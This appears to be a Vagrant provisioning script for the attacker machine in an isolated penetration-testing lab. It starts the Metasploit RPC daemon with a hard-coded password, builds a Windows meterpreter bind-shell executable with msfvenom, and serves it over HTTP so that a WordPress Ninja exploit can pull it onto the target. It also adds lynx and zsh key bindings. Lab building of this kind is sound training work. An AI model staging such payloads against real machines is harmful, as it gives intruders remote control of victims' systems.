#!/bin/bash

echo "Bootstrapping attacker"
sudo systemctl stop NetworkManager.service

su vagrant -c 'msfrpcd -P msfpassword'

# Host the Windows meterpreter payload that the wp_ninja exploit pulls onto the
# target. The lab has no internet, so the payload is served from the attacker
# instead of a public URL (bind_tcp on 4444, matching exploit_wp_ninja).
PAYLOAD_DIR=/opt/payloads
mkdir -p "$PAYLOAD_DIR"
msfvenom -p windows/meterpreter/bind_tcp LPORT=4444 -f exe -o "$PAYLOAD_DIR/windows_bind_meterpreter_4444.exe"
setsid python3 -m http.server 8000 --bind 0.0.0.0 --directory "$PAYLOAD_DIR" </dev/null >/var/log/payload-http.log 2>&1 &

sudo apt update
sudo apt install -y lynx # lynx is a useful tool for debugging http servers
echo "accept_all_cookies=on" >> /home/vagrant/.lynxrc

#sudo apt remove -y libwacom2
#sudo apt install -y libwacom9
#sudo apt upgrade -y metasploit-framework

# partial search in console...
echo 'autoload -U up-line-or-beginning-search' >> ~/.zshrc
echo 'autoload -U down-line-or-beginning-search' >> ~/.zshrc
echo 'zle -N up-line-or-beginning-search' >> ~/.zshrc
echo 'zle -N down-line-or-beginning-search' >> ~/.zshrc
echo 'bindkey "$key[Up]" up-line-or-beginning-search' >> ~/.zshrc
echo 'bindkey "$key[Down]" down-line-or-beginning-search' >> ~/.zshrc